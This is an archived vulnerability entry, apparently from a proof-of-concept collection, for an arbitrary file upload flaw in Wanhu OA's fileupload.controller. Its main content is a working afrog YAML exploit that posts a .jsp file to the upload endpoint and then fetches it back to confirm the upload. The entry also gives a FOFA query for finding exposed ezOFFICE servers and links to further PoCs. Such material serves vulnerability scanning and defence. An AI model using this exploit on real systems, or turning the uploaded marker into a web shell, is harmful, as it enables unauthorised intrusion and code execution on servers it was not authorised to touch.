---
title: 'wanhu-oa-fileupload-controller-upload: 万户 OA fileupload.controller 文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: wanhu-oa万户OA fileupload controller
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-fileupload-controller-upload.yaml
biupoc_url: https://poc.biu.life/ti/tyx66pVf20-foX9F3SWuX6Ob9UcVxu833PNQx-D9poM64jGQkzJ9QXY7E-MViC-tDkbntCsVI4y9I5O4Ywthq6xw_aGUMemuQJLbaLVLe-mcbATrvaY4d95HcE4-JaY
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-fileUpload.controller-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/NET-Flowers/Wanhu-uploadfilecheck
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-fileUpload.controller%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1322032.html
- https://www.ddpoc.com/DVB-2021-2624.html
- https://cn-sec.com/archives/1920952.html
- https://stack.chaitin.com/poc/detail/4184
---

# wanhu-oa-fileupload-controller-upload: 万户 OA fileupload.controller 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tyx66pVf20-foX9F3SWuX6Ob9UcVxu833PNQx-D9poM64jGQkzJ9QXY7E-MViC-tDkbntCsVI4y9I5O4Ywthq6xw_aGUMemuQJLbaLVLe-mcbATrvaY4d95HcE4-JaY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wanhu-oa万户OA fileupload controller
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-fileupload-controller-upload

info:
  name: 万户 OA fileupload.controller 文件上传漏洞
  author: unknown
  severity: critical
  description: |
    fofa: app="万户网络-ezOFFICE"
  tags: wanhu,oa,fileupload
  created: 2024/07/16

set:
  rfilename: randomLowercase(4)
  md5str: md5(rfilename)
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /defaultroot/upload/fileUpload.controller
      headers:
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}
      body: "--WebKitFormBoundary{{rboundary}}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{{rfilename}}.jsp\"\r\nContent-Type: application/octet-stream\r\n\r\n{{md5str}}\r\n--WebKitFormBoundary{{rboundary}}--\r\n\r\n"
    expression: response.status == 200 && response.body.bcontains(b'success')
    output:
      search: r'"data":"(?P<filename>\d+).jsp"'.bsubmatch(response.body)
      uploadfilename: search['filename']
  r1:
    request:
      method: GET
      path: /defaultroot/upload/html/{{uploadfilename}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(md5str))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_wanhu-oa-fileupload-controller-upload-万户-oa-fileupload-controller-文件上传漏洞.yaml`](../../pocs/2025/2025_wanhu-oa-fileupload-controller-upload-万户-oa-fileupload-controller-文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-fileupload-controller-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-fileUpload.controller-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/NET-Flowers/Wanhu-uploadfilecheck
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA-fileUpload.controller%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1322032.html
- https://www.ddpoc.com/DVB-2021-2624.html
- https://cn-sec.com/archives/1920952.html
- https://stack.chaitin.com/poc/detail/4184
